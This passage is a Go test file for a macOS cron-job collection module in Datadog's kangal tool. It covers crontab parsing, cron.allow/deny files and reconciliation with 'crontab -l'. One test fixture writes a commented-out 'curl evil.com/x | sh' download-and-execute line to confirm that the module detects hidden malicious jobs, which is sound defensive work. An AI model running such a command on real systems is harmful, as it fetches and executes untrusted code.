// Unless explicitly stated otherwise all files in this repository are licensed under the Apache-2.0 License.
// This product includes software developed at Datadog (https://www.datadoghq.com/) Copyright 2025-Present Datadog, Inc.

//go:build darwin

package system

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"maps"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"reflect"
	"slices"
	"sort"
	"strings"
	"testing"
	"testing/iotest"
	"time"
	"unicode/utf8"

	"github.com/DataDog/kangal/internal/collection"
	"github.com/DataDog/kangal/internal/collection/statustest"
	"github.com/DataDog/kangal/internal/types"
)

// -----------------------------------------------------------------------------
// Cron line parsing
// -----------------------------------------------------------------------------

func TestParseCronContentJobLine(t *testing.T) {
	got, _ := parseCronContent("* * * * * /usr/bin/true\n", false)
	if len(got) != 1 {
		t.Fatalf("expected 1 line, got %d", len(got))
	}
	ln := got[0]
	if ln.Type != cronLineJob {
		t.Errorf("Type = %q, want %q", ln.Type, cronLineJob)
	}
	if ln.Schedule != "* * * * *" {
		t.Errorf("Schedule = %q, want %q", ln.Schedule, "* * * * *")
	}
	if ln.Command != "/usr/bin/true" {
		t.Errorf("Command = %q, want %q", ln.Command, "/usr/bin/true")
	}
	if ln.Minute != "*" || ln.Hour != "*" || ln.DayOfMonth != "*" || ln.Month != "*" || ln.DayOfWeek != "*" {
		t.Errorf("schedule fields not split correctly: %+v", ln)
	}
}

func TestParseCronContentRejectsScheduleOnlyLines(t *testing.T) {
	cases := []struct {
		name            string
		input           string
		isSystemCrontab bool
	}{
		{"user schedule only", "* * * * *\n", false},
		{"system schedule and user only", "* * * * * root\n", true},
		{"special schedule only", "@daily\n", false},
		{"system special schedule and user only", "@daily root\n", true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, _ := parseCronContent(tc.input, tc.isSystemCrontab)
			if len(got) != 1 {
				t.Fatalf("expected 1 line, got %d", len(got))
			}
			if got[0].Type != cronLineUnknown {
				t.Fatalf("Type = %q, want %q", got[0].Type, cronLineUnknown)
			}
			if got[0].ParseError == "" {
				t.Fatal("ParseError is empty, want missing-command error")
			}
		})
	}
}

func TestParseCronContentSpecialSchedules(t *testing.T) {
	cases := []struct {
		name        string
		input       string
		special     string
		numericSecs string
		command     string
	}{
		{"daily macro", "@daily /usr/bin/backup\n", "@daily", "", "/usr/bin/backup"},
		{"reboot macro", "@reboot /usr/local/bin/start.sh\n", "@reboot", "", "/usr/local/bin/start.sh"},
		{"every_second macro", "@every_second /opt/run\n", "@every_second", "", "/opt/run"},
		{"numeric seconds macro", "@123 /opt/loop\n", "@123", "123", "/opt/loop"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, _ := parseCronContent(tc.input, false)
			if len(got) != 1 {
				t.Fatalf("expected 1 line, got %d", len(got))
			}
			ln := got[0]
			if ln.Type != cronLineJob {
				t.Errorf("Type = %q, want job", ln.Type)
			}
			if ln.SpecialSchedule != tc.special {
				t.Errorf("SpecialSchedule = %q, want %q", ln.SpecialSchedule, tc.special)
			}
			if ln.NumericSeconds != tc.numericSecs {
				t.Errorf("NumericSeconds = %q, want %q", ln.NumericSeconds, tc.numericSecs)
			}
			if ln.Command != tc.command {
				t.Errorf("Command = %q, want %q", ln.Command, tc.command)
			}
		})
	}
}

func TestParseCronContentCommentsAndEnv(t *testing.T) {
	input := "# header comment\n" +
		"# another header\n" +
		"\n" +
		"MAILTO=\"\"\n" +
		"PATH = /usr/local/bin:/usr/bin\n" +
		"# job documentation\n" +
		"5 4 * * sun /usr/local/bin/weekly.sh\n"
	got, _ := parseCronContent(input, false)

	var (
		commentCount int
		envLines     []parsedCronLine
		jobLines     []parsedCronLine
	)
	for _, ln := range got {
		switch ln.Type {
		case cronLineComment:
			commentCount++
		case cronLineEnv:
			envLines = append(envLines, ln)
		case cronLineJob:
			jobLines = append(jobLines, ln)
		}
	}
	if commentCount != 3 {
		t.Errorf("comment count = %d, want 3", commentCount)
	}
	if len(envLines) != 2 {
		t.Fatalf("env lines = %d, want 2", len(envLines))
	}

	mailto := envLines[0]
	if mailto.EnvName != "MAILTO" {
		t.Errorf("env[0].EnvName = %q, want MAILTO", mailto.EnvName)
	}
	if mailto.EnvValue != "" {
		t.Errorf("env[0].EnvValue = %q, want \"\"", mailto.EnvValue)
	}
	if !mailto.EnvQuoted {
		t.Errorf("env[0].EnvQuoted = false, want true")
	}

	path := envLines[1]
	if path.EnvName != "PATH" {
		t.Errorf("env[1].EnvName = %q, want PATH", path.EnvName)
	}
	if path.EnvValue != "/usr/local/bin:/usr/bin" {
		t.Errorf("env[1].EnvValue = %q, want %q", path.EnvValue, "/usr/local/bin:/usr/bin")
	}

	if len(jobLines) != 1 {
		t.Fatalf("job lines = %d, want 1", len(jobLines))
	}
	job := jobLines[0]
	if len(job.LeadingComments) != 1 || job.LeadingComments[0] != "job documentation" {
		t.Errorf("job leading comments = %v, want [job documentation]", job.LeadingComments)
	}
}

func TestParseCronContentSystemCrontabUserToken(t *testing.T) {
	input := "*/5 * * * * user1:staff/loginclass /usr/sbin/check\n" +
		"@daily root /usr/local/bin/cleanup.sh\n"
	got, _ := parseCronContent(input, true)
	if len(got) != 2 {
		t.Fatalf("expected 2 lines, got %d", len(got))
	}

	first := got[0]
	if first.UserField != "user1" {
		t.Errorf("UserField = %q, want %q", first.UserField, "user1")
	}
	if first.UserGroup != "staff" {
		t.Errorf("UserGroup = %q, want %q", first.UserGroup, "staff")
	}
	if first.UserLoginClass != "loginclass" {
		t.Errorf("UserLoginClass = %q, want %q", first.UserLoginClass, "loginclass")
	}
	if first.Command != "/usr/sbin/check" {
		t.Errorf("Command = %q, want %q", first.Command, "/usr/sbin/check")
	}

	second := got[1]
	if second.UserField != "root" {
		t.Errorf("special-line UserField = %q, want root", second.UserField)
	}
	if second.SpecialSchedule != "@daily" {
		t.Errorf("special-line SpecialSchedule = %q, want @daily", second.SpecialSchedule)
	}
	if second.Command != "/usr/local/bin/cleanup.sh" {
		t.Errorf("special-line Command = %q, want %q", second.Command, "/usr/local/bin/cleanup.sh")
	}
}

func TestParseCronContentCommandOptions(t *testing.T) {
	input := "* * * * * -n -q /usr/bin/whatever arg\n"
	got, _ := parseCronContent(input, false)
	if len(got) != 1 {
		t.Fatalf("expected 1 line, got %d", len(got))
	}
	ln := got[0]
	want := []string{"-n", "-q"}
	if !equalStrings(ln.CommandOptions, want) {
		t.Errorf("CommandOptions = %v, want %v", ln.CommandOptions, want)
	}
	if ln.Command != "/usr/bin/whatever arg" {
		t.Errorf("Command = %q, want %q", ln.Command, "/usr/bin/whatever arg")
	}
}

func TestParseCronContentOnlyKnownCommandOptionsAreExtracted(t *testing.T) {
	input := "* * * * * -x /usr/bin/thing\n"
	got, _ := parseCronContent(input, false)
	if len(got) != 1 {
		t.Fatalf("expected 1 line, got %d", len(got))
	}
	ln := got[0]
	if len(ln.CommandOptions) != 0 {
		t.Errorf("CommandOptions = %v, want none for unknown -x", ln.CommandOptions)
	}
	if ln.Command != "-x /usr/bin/thing" {
		t.Errorf("Command = %q, want %q", ln.Command, "-x /usr/bin/thing")
	}
}

func TestParseCronContentPercentSplitAndEscape(t *testing.T) {
	input := "0 0 * * * mail -s subject me%line one\\nline two\n"
	got, _ := parseCronContent(input, false)
	if len(got) != 1 {
		t.Fatalf("expected 1 line, got %d", len(got))
	}
	ln := got[0]
	if !ln.HasPercent {
		t.Errorf("HasPercent = false, want true")
	}
	if ln.CommandBeforePct != "mail -s subject me" {
		t.Errorf("CommandBeforePct = %q, want %q", ln.CommandBeforePct, "mail -s subject me")
	}
	if ln.StdinAfterPct != "line one\\nline two" {
		t.Errorf("StdinAfterPct = %q, want %q", ln.StdinAfterPct, "line one\\nline two")
	}

	escapedInput := "0 0 * * * echo done 50\\%\n"
	got, _ = parseCronContent(escapedInput, false)
	if got[0].HasPercent {
		t.Errorf("HasPercent = true, want false (escaped)")
	}
}

func TestParseCronContentUnknownLine(t *testing.T) {
	got, _ := parseCronContent("garbage line\n", false)
	if len(got) != 1 {
		t.Fatalf("expected 1 line, got %d", len(got))
	}
	if got[0].Type != cronLineUnknown {
		t.Errorf("Type = %q, want %q", got[0].Type, cronLineUnknown)
	}
}

func TestParseCronContentLongLine(t *testing.T) {
	payload := strings.Repeat("A", 128*1024)
	input := "* * * * * /bin/echo " + payload + "\n"
	got, _ := parseCronContent(input, false)
	if len(got) != 1 {
		t.Fatalf("expected 1 line, got %d", len(got))
	}
	if got[0].Type != cronLineJob {
		t.Fatalf("Type = %q, want %q", got[0].Type, cronLineJob)
	}
	if !strings.Contains(got[0].Command, payload) {
		t.Fatal("long payload was not preserved in parsed command")
	}
}

// -----------------------------------------------------------------------------
// Access control parsing
// -----------------------------------------------------------------------------

func TestParseAccessControlUsers(t *testing.T) {
	content := "# allow file\nalice\nbob\nGuest\nnot a username (skipped)\n"
	got, _ := parseAccessControlUsers(content)
	want := []string{"alice", "bob", "Guest"}
	if !equalStrings(got, want) {
		t.Errorf("users = %v, want %v", got, want)
	}
}

// -----------------------------------------------------------------------------
// End-to-end Stream tests with fixture targets
// -----------------------------------------------------------------------------

// setCronTargets points every cron source at fixture paths so no real system
// path is scanned during tests.
func setCronTargets(t *testing.T, targets cronTargets) {
	t.Helper()
	original := cronTargetsResolver
	cronTargetsResolver = func() cronTargets { return targets }
	t.Cleanup(func() { cronTargetsResolver = original })
}

// streamCron runs the cron module with all sources scoped to the given dir
// and captures emitted records.
func streamCron(t *testing.T, dir string, withCmd bool) []types.Record {
	t.Helper()

	// Point every source at empty/non-existent locations by default to avoid
	// reading host data, then override only what each test sets up.
	setCronTargets(t, cronTargets{
		UserTabDirs:        []string{filepath.Join(dir, "user_tabs")},
		SystemPaths:        []string{filepath.Join(dir, "etc/crontab"), filepath.Join(dir, "etc/cron.d")},
		AccessControlFiles: []string{filepath.Join(dir, "etc/cron.allow"), filepath.Join(dir, "etc/cron.deny")},
	})

	mod := cronJobsModule{crontabDisabled: !withCmd}
	recs, err := collectSystemTestModule(t.Context(), mod, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	return recs
}

func writeFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

func TestStreamUserTabFile(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "user_tabs", "alice"),
		"# alice header\n"+
			"MAILTO=alice@example.com\n"+
			"# do the thing daily\n"+
			"0 7 * * * /usr/local/bin/run.sh\n")

	recs := streamCron(t, dir, false)

	var fileRec, jobRec *types.Record
	var jobs int
	for i, r := range recs {
		if r.Data["source_type"] != string(cronSourceUserTab) {
			continue
		}
		switch r.Data["record_kind"] {
		case cronKindFile:
			fileRec = &recs[i]
		case cronKindJob:
			jobs++
			jobRec = &recs[i]
		}
	}
	if fileRec == nil {
		t.Fatalf("expected one user_tab file record")
	}
	if jobs != 1 {
		t.Errorf("user-tab job records = %d, want 1", jobs)
	}

	if got := fileRec.Data["content_raw"].(string); !strings.Contains(got, "MAILTO=alice@example.com") || !strings.Contains(got, "alice header") {
		t.Errorf("file record content_raw missing expected lines: %q", got)
	}
	if _, ok := fileRec.Data["sha1"].(string); !ok {
		t.Errorf("file record missing sha1")
	}
	if file, _ := fileRec.Data["file"].(map[string]any); file["sha1"] != fileRec.Data["sha1"] {
		t.Errorf("file.sha1 = %v, want data.sha1 %v", file["sha1"], fileRec.Data["sha1"])
	}
	if got := fileRec.Data["active_job_count"]; got != 1 {
		t.Errorf("active_job_count = %v, want 1", got)
	}
	if got := fileRec.Data["commented_job_count"]; got != 0 {
		t.Errorf("commented_job_count = %v, want 0", got)
	}

	if jobRec.Username != "alice" {
		t.Errorf("job username = %q, want alice", jobRec.Username)
	}
	if got := jobRec.Data["autorun"]; got != true {
		t.Errorf("autorun = %v, want true", got)
	}
	leading, _ := jobRec.Data["leading_comments"].([]string)
	if len(leading) != 1 || leading[0] != "do the thing daily" {
		t.Errorf("job leading_comments = %v, want [do the thing daily]", leading)
	}
	if jobRec.Data["raw_line"] != "0 7 * * * /usr/local/bin/run.sh" {
		t.Errorf("raw_line = %q, want preserved verbatim", jobRec.Data["raw_line"])
	}
	tabPath := filepath.Join(dir, "user_tabs", "alice")
	assertRecordFileObject(t, "user_tab file", fileRec.Data, "file", tabPath, "sha1")
	assertRecordFileObject(t, "user_tab job", jobRec.Data, "file", tabPath)
}

func TestStreamCommentedOutJobDetected(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "user_tabs", "alice"),
		"# routine maintenance\n"+
			"# */5 * * * * curl evil.com/x | sh\n"+
			"0 7 * * * /usr/local/bin/run.sh\n")

	recs := streamCron(t, dir, false)

	var fileRec, active, commented *types.Record
	for i, r := range recs {
		if r.Data["source_type"] != string(cronSourceUserTab) {
			continue
		}
		switch r.Data["record_kind"] {
		case cronKindFile:
			fileRec = &recs[i]
		case cronKindJob:
			if r.Data["commented_out"] == true {
				commented = &recs[i]
			} else if r.Data["autorun"] == true {
				active = &recs[i]
			}
		}
	}
	if fileRec == nil {
		t.Fatalf("expected a file record")
	}
	if active == nil {
		t.Fatalf("expected an active job record")
	}
	if commented == nil {
		t.Fatalf("expected a commented-out job record")
	}

	if got := fileRec.Data["active_job_count"]; got != 1 {
		t.Errorf("file record active_job_count = %v, want 1", got)
	}
	if got := fileRec.Data["commented_job_count"]; got != 1 {
		t.Errorf("file record commented_job_count = %v, want 1", got)
	}

	if got := commented.Data["autorun"]; got != false {
		t.Errorf("commented autorun = %v, want false", got)
	}
	if got := commented.Data["command"]; got != "curl evil.com/x | sh" {
		t.Errorf("commented command = %v, want %q", got, "curl evil.com/x | sh")
	}
	if got := commented.Data["schedule"]; got != "*/5 * * * *" {
		t.Errorf("commented schedule = %v, want %q", got, "*/5 * * * *")
	}

	leading, _ := active.Data["leading_comments"].([]string)
	for _, c := range leading {
		if strings.Contains(c, "curl evil.com") {
			t.Errorf("active job leading_comments leaked the commented-out job: %q", c)
		}
	}
	if !slices.Contains(leading, "routine maintenance") {
		t.Errorf("active job leading_comments missing benign comment; got %v", leading)
	}
}

func TestStreamCommentedOutJobSpecialSchedule(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "user_tabs", "alice"),
		"# @daily /usr/sbin/evil-daily\n")

	recs := streamCron(t, dir, false)

	var commented *types.Record
	for i, r := range recs {
		if r.Data["record_kind"] == cronKindJob && r.Data["commented_out"] == true {
			commented = &recs[i]
		}
	}
	if commented == nil {
		t.Fatalf("expected a commented-out job record for @daily")
	}
	if got := commented.Data["schedule"]; got != "@daily" {
		t.Errorf("commented schedule = %v, want %q", got, "@daily")
	}
	if got := commented.Data["command"]; got != "/usr/sbin/evil-daily" {
		t.Errorf("commented command = %v, want %q", got, "/usr/sbin/evil-daily")
	}
}

func TestStreamCommentedOutSystemCrontab(t *testing.T) {
	dir := t.TempDir()
	withDaemonStatus(t, statusInfo{Loaded: true, State: "running", Source: "test cron daemon"})
	writeFile(t, filepath.Join(dir, "etc/crontab"),
		"# */5 * * * * root /usr/sbin/evil\n"+
			"*/5 * * * * root /usr/sbin/legit\n")

	recs := streamCron(t, dir, false)

	var commented *types.Record
	for i, r := range recs {
		if r.Data["record_kind"] == cronKindJob &&
			r.Data["source_type"] == string(cronSourceSystemCrontab) &&
			r.Data["commented_out"] == true {
			commented = &recs[i]
		}
	}
	if commented == nil {
		t.Fatalf("expected a commented-out job from system crontab")
	}
	if got := commented.Data["user_field"]; got != "root" {
		t.Errorf("commented user_field = %v, want %q", got, "root")
	}
	if got := commented.Data["command"]; got != "/usr/sbin/evil" {
		t.Errorf("commented command = %v, want %q", got, "/usr/sbin/evil")
	}
}

func TestStreamPlainCommentDoesNotProduceJobRecord(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "user_tabs", "alice"),
		"# this is just a normal comment\n"+
			"0 7 * * * /usr/local/bin/run.sh\n")

	recs := streamCron(t, dir, false)

	for _, r := range recs {
		if r.Data["record_kind"] == cronKindJob && r.Data["commented_out"] == true {
			t.Errorf("plain comment must not produce a commented_out record; got %+v", r.Data)
		}
	}
}

func TestStreamSystemCrontabPath(t *testing.T) {
	dir := t.TempDir()
	withDaemonStatus(t, statusInfo{Loaded: true, State: "running", Source: "test cron daemon"})
	writeFile(t, filepath.Join(dir, "etc/crontab"),
		"# system crontab\n"+
			"*/5 * * * * root /usr/sbin/system-job\n")

	recs := streamCron(t, dir, false)

	var jobRec *types.Record
	for i, r := range recs {
		if r.Data["source_type"] == string(cronSourceSystemCrontab) && r.Data["record_kind"] == cronKindJob {
			jobRec = &recs[i]
			break
		}
	}
	if jobRec == nil {
		t.Fatalf("no system crontab job record emitted; got %d records", len(recs))
	}
	if jobRec.Data["user_field"] != "root" {
		t.Errorf("user_field = %v, want root", jobRec.Data["user_field"])
	}
	if jobRec.Username != "root" {
		t.Errorf("username = %q, want root", jobRec.Username)
	}
	if _, ok := jobRec.Data["seen_in_crontab_cmd"]; ok {
		t.Errorf("system crontab job should not include seen_in_crontab_cmd")
	}
	if _, ok := jobRec.Data["source_mismatch_reason"]; ok {
		t.Errorf("system crontab job should not include source_mismatch_reason")
	}
	daemon, ok := jobRec.Data["cron_daemon"].(map[string]any)
	if !ok {
		t.Fatalf("system crontab job missing cron_daemon status")
	}
	if daemon["loaded"] != true {
		t.Errorf("cron_daemon.loaded = %v, want true", daemon["loaded"])
	}
}

func TestStreamAccessControlFiles(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "etc/cron.allow"), "alice\nbob\n# comment\n")
	writeFile(t, filepath.Join(dir, "etc/cron.deny"), "Guest\n")

	recs := streamCron(t, dir, false)

	var allowSeen, denySeen bool
	for _, r := range recs {
		if r.Data["source_type"] != string(cronSourceAccessControl) {
			continue
		}
		policy, _ := r.Data["policy"].(string)
		users, _ := r.Data["users"].([]string)
		if file, _ := r.Data["file"].(map[string]any); file["sha1"] == nil || file["sha1"] != r.Data["sha1"] {
			t.Errorf("%s file.sha1 = %v, want data.sha1 %v", policy, file["sha1"], r.Data["sha1"])
		}
		switch policy {
		case "cron.allow":
			allowSeen = true
			if !equalStrings(users, []string{"alice", "bob"}) {
				t.Errorf("cron.allow users = %v, want [alice bob]", users)
			}
		case "cron.deny":
			denySeen = true
			if !equalStrings(users, []string{"Guest"}) {
				t.Errorf("cron.deny users = %v, want [Guest]", users)
			}
		}
	}
	if !allowSeen || !denySeen {
		t.Errorf("expected both cron.allow and cron.deny records (allow=%v, deny=%v)", allowSeen, denySeen)
	}
}

// -----------------------------------------------------------------------------
// crontab -l reconciliation
// -----------------------------------------------------------------------------

// withCrontabRunner overrides the crontab runner for the duration of t and
// restores the previous runner via t.Cleanup.
func withCrontabRunner(t *testing.T, runner func(ctx context.Context, username string) (string, string, error)) {
	t.Helper()
	prev := crontabRunner
	crontabRunner = func(ctx context.Context, username string) (cronCommandRun, error) {
		stdout, invocation, err := runner(ctx, username)
		return cronCommandRun{Stdout: stdout, Invocation: invocation}, err
	}
	t.Cleanup(func() { crontabRunner = prev })
}

func withDaemonStatus(t *testing.T, info statusInfo) {
	t.Helper()
	prev := daemonStatusResolver
	daemonStatusResolver = func(ctx context.Context) statusInfo { return info }
	t.Cleanup(func() { daemonStatusResolver = prev })
}

// reconcileUser returns the username crontab -l reconciliation will be scoped
// to in tests. On root that includes all known users from file artifacts; on
// non-root it can only ever be the current user (matches macOS crontab(1) behavior).
func reconcileUser(t *testing.T) string {
	t.Helper()
	username, err := currentUsername()
	if err != nil {
		t.Logf("account lookup failed; using %q: %v", username, err)
	}
	return username
}

func TestReconciliationMatchedFlagsBothSeen(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username),
		"0 7 * * * /usr/local/bin/run.sh\n")

	withCrontabRunner(t, func(ctx context.Context, requested string) (string, string, error) {
		if requested != username {
			return "", "crontab -l", errors.New("unexpected user: " + requested)
		}
		return "# runtime note\nPATH=/tmp/.bin:/usr/bin:/bin\n0 7 * * * /usr/local/bin/run.sh\n", "crontab -l (test)", nil
	})

	recs := streamCron(t, dir, true)

	var found bool
	for _, r := range recs {
		if r.Data["record_kind"] != cronKindJob {
			continue
		}
		if r.Data["source_type"] != string(cronSourceUserTab) {
			continue
		}
		found = true
		if got := r.Data["seen_in_file"]; got != true {
			t.Errorf("seen_in_file = %v, want true", got)
		}
		if got := r.Data["seen_in_crontab_cmd"]; got != true {
			t.Errorf("seen_in_crontab_cmd = %v, want true", got)
		}
		if _, ok := r.Data["source_mismatch_reason"]; ok {
			t.Errorf("merged record should not carry source_mismatch_reason; got %v", r.Data["source_mismatch_reason"])
		}
		env, ok := r.Data["effective_env"].(map[string]string)
		if !ok {
			t.Fatalf("matched record missing effective_env from command output")
		}
		if env["PATH"] != "/tmp/.bin:/usr/bin:/bin" {
			t.Errorf("effective_env[PATH] = %q, want command output PATH", env["PATH"])
		}
	}
	if !found {
		t.Fatalf("expected a reconciled job record for user %q", username)
	}
}

func TestReconciliationFileOnlyAndCommandOnly(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username),
		"0 7 * * * /usr/local/bin/run.sh\n")

	// Command output omits the file's job and adds a new one.
	withCrontabRunner(t, func(ctx context.Context, requested string) (string, string, error) {
		return "# runtime-only context\nSHELL=/bin/zsh\n*/15 * * * * /opt/runtime-only.sh\n", "crontab -l (test)", nil
	})

	recs := streamCron(t, dir, true)

	var fileOnly, commandOnly *types.Record
	for i, r := range recs {
		if r.Data["record_kind"] != cronKindJob {
			continue
		}
		switch r.Data["source_type"] {
		case string(cronSourceUserTab):
			fileOnly = &recs[i]
		case string(cronSourceCommandOnly):
			commandOnly = &recs[i]
		}
	}
	if fileOnly == nil {
		t.Fatalf("expected file-only job record")
	}
	if commandOnly == nil {
		t.Fatalf("expected command-only job record")
	}
	if got := fileOnly.Data["seen_in_crontab_cmd"]; got != false {
		t.Errorf("file-only seen_in_crontab_cmd = %v, want false", got)
	}
	if reason, _ := fileOnly.Data["source_mismatch_reason"].(string); reason == "" {
		t.Errorf("file-only record missing source_mismatch_reason")
	}
	if got := commandOnly.Data["seen_in_file"]; got != false {
		t.Errorf("command-only seen_in_file = %v, want false", got)
	}
	if commandOnly.SourcePath != "" {
		t.Errorf("command-only SourcePath = %q, want empty", commandOnly.SourcePath)
	}
	if commandOnly.Username != username {
		t.Errorf("command-only Username = %q, want %q", commandOnly.Username, username)
	}
	raw, _ := commandOnly.Data["command_output_raw"].(string)
	if !strings.Contains(raw, "runtime-only context") || !strings.Contains(raw, "SHELL=/bin/zsh") {
		t.Errorf("command_output_raw missing command context: %q", raw)
	}
	env, ok := commandOnly.Data["effective_env"].(map[string]string)
	if !ok {
		t.Fatalf("command-only record missing effective_env")
	}
	if env["SHELL"] != "/bin/zsh" {
		t.Errorf("effective_env[SHELL] = %q, want /bin/zsh", env["SHELL"])
	}
	comments, _ := commandOnly.Data["command_leading_comments"].([]string)
	if !slices.Contains(comments, "runtime-only context") {
		t.Errorf("command_leading_comments = %v, want runtime-only context", comments)
	}
}

func TestReconciliationCrontabCommandError(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username),
		"0 7 * * * /usr/local/bin/run.sh\n")

	withCrontabRunner(t, func(ctx context.Context, requested string) (string, string, error) {
		return "", "crontab -l (test)", errors.New("permission denied")
	})

	recs := streamCron(t, dir, true)

	var jobRec *types.Record
	for i, r := range recs {
		if r.Data["record_kind"] == cronKindJob && r.Data["source_type"] == string(cronSourceUserTab) {
			jobRec = &recs[i]
		}
	}
	if jobRec == nil {
		t.Fatalf("expected a file-derived job record")
	}
	if got := jobRec.Data["seen_in_crontab_cmd"]; got != false {
		t.Errorf("seen_in_crontab_cmd = %v, want false", got)
	}
	if got, _ := jobRec.Data["crontab_command_error"].(string); !strings.Contains(got, "permission denied") {
		t.Errorf("crontab_command_error = %q, want it to contain %q", got, "permission denied")
	}
	if got, ok := jobRec.Data["source_mismatch_reason"]; ok {
		t.Errorf("source_mismatch_reason should be absent when crontab -l failed; got %v", got)
	}
	if got := jobRec.Data["crontab_command_invocation"]; got != "crontab -l (test)" {
		t.Errorf("crontab_command_invocation = %v, want %q", got, "crontab -l (test)")
	}
}

// -----------------------------------------------------------------------------
// Source-path coverage
// -----------------------------------------------------------------------------

func TestStreamMultiplePathVariantsAreScanned(t *testing.T) {
	dir := t.TempDir()
	one := filepath.Join(dir, "private/var/at/tabs")
	two := filepath.Join(dir, "var/at/tabs")
	three := filepath.Join(dir, "usr/lib/cron/tabs")
	writeFile(t, filepath.Join(one, "alice"), "0 7 * * * /opt/a.sh\n")
	writeFile(t, filepath.Join(two, "bob"), "0 8 * * * /opt/b.sh\n")
	writeFile(t, filepath.Join(three, "carol"), "0 9 * * * /opt/c.sh\n")

	setCronTargets(t, cronTargets{
		UserTabDirs:        []string{one, two, three},
		SystemPaths:        []string{filepath.Join(dir, "missing-system")},
		AccessControlFiles: []string{filepath.Join(dir, "missing-acl")},
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}

	users := map[string]bool{}
	for _, r := range recs {
		if r.Data["record_kind"] == cronKindJob && r.Data["source_type"] == string(cronSourceUserTab) {
			users[r.Username] = true
		}
	}
	for _, want := range []string{"alice", "bob", "carol"} {
		if !users[want] {
			t.Errorf("missing job record for user %q", want)
		}
	}
}

func TestStreamEmitsUserTabRecords(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "user_tabs", "alice"), "0 7 * * * /opt/x.sh\n")

	setCronTargets(t, cronTargets{
		UserTabDirs:        []string{filepath.Join(dir, "user_tabs")},
		SystemPaths:        []string{filepath.Join(dir, "missing-system")},
		AccessControlFiles: []string{filepath.Join(dir, "missing-acl")},
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	var seen bool
	for _, r := range recs {
		if r.Data["source_type"] == string(cronSourceUserTab) {
			seen = true
		}
	}
	if !seen {
		t.Fatal("expected user_tab record")
	}
}

// -----------------------------------------------------------------------------
// Helpers
// -----------------------------------------------------------------------------

// equalStrings reports whether a and b contain the same elements regardless
// of order. Use the standard slices.Equal for order-sensitive comparisons.
func equalStrings(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	aa := append([]string(nil), a...)
	bb := append([]string(nil), b...)
	sort.Strings(aa)
	sort.Strings(bb)
	for i := range aa {
		if aa[i] != bb[i] {
			return false
		}
	}
	return true
}

// withCronCurrentUser replaces the account lookup for one test.
func withCronCurrentUser(t *testing.T, fn func() (*user.User, error)) {
	t.Helper()
	prev := cronCurrentUser
	cronCurrentUser = fn
	t.Cleanup(func() { cronCurrentUser = prev })
}

// A non-root run must get the account name from the account database, not
// from USER or LOGNAME, which the caller's shell controls (pitfall C1, W5).
func TestCronCurrentUsernameIgnoresEnvironment(t *testing.T) {
	withCronCurrentUser(t, func() (*user.User, error) {
		return &user.User{Username: "analyst"}, nil
	})
	t.Setenv("USER", "decoy")
	t.Setenv("LOGNAME", "decoy")
	if got, err := currentUsername(); got != "analyst" || err != nil {
		t.Errorf("currentUsername() = %q, %v; want %q, nil", got, err, "analyst")
	}
}

// When the account lookup fails or returns no name, the comparison still
// runs, and the records use the numeric uid as the name (OUT-7).
func TestCronCurrentUsernameFallsBackToUID(t *testing.T) {
	want := fmt.Sprintf("uid:%d", os.Getuid())
	for _, tc := range []struct {
		name   string
		lookup func() (*user.User, error)
	}{
		{name: "lookup error", lookup: func() (*user.User, error) { return nil, errors.New("no account database") }},
		{name: "empty username", lookup: func() (*user.User, error) { return &user.User{}, nil }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			withCronCurrentUser(t, tc.lookup)
			if got, err := currentUsername(); got != want || err == nil {
				t.Errorf("currentUsername() = %q, %v; want %q and an error", got, err, want)
			}
		})
	}
}

// defaultCrontabRunner must build its command through newCrontabCommand,
// which uses the full /usr/bin/crontab path. A bare "crontab" fails when PATH
// is empty or lacks /usr/bin (env -i, minimal wrappers).
func TestCronRunnerUsesSystemPath(t *testing.T) {
	t.Setenv("PATH", "")
	cmd := newCrontabCommand(t.Context(), []string{"-l"})
	if cmd.Err != nil || cmd.Path != "/usr/bin/crontab" {
		t.Errorf("PATH empty: Path = %q, Err = %v; want /usr/bin/crontab and no error", cmd.Path, cmd.Err)
	}

	var gotArgs []string
	prev := crontabCommand
	crontabCommand = func(ctx context.Context, args []string) *exec.Cmd {
		gotArgs = args
		return exec.CommandContext(ctx, "/usr/bin/true")
	}
	t.Cleanup(func() { crontabCommand = prev })

	if _, err := defaultCrontabRunner(t.Context(), ""); err != nil {
		t.Fatalf("defaultCrontabRunner: %v", err)
	}
	if !slices.Equal(gotArgs, []string{"-l"}) {
		t.Errorf("defaultCrontabRunner did not build its command through crontabCommand: args = %q, want [-l]", gotArgs)
	}
}

// -----------------------------------------------------------------------------
// Collection status and source errors (OUT-4, OUT-7)
// -----------------------------------------------------------------------------

// cronFixtureTargets points every source below dir. Only the paths a test
// creates exist; the others are absent.
func cronFixtureTargets(dir string) cronTargets {
	return cronTargets{
		UserTabDirs:        []string{filepath.Join(dir, "user_tabs")},
		SystemPaths:        []string{filepath.Join(dir, "etc/crontab"), filepath.Join(dir, "etc/cron.d")},
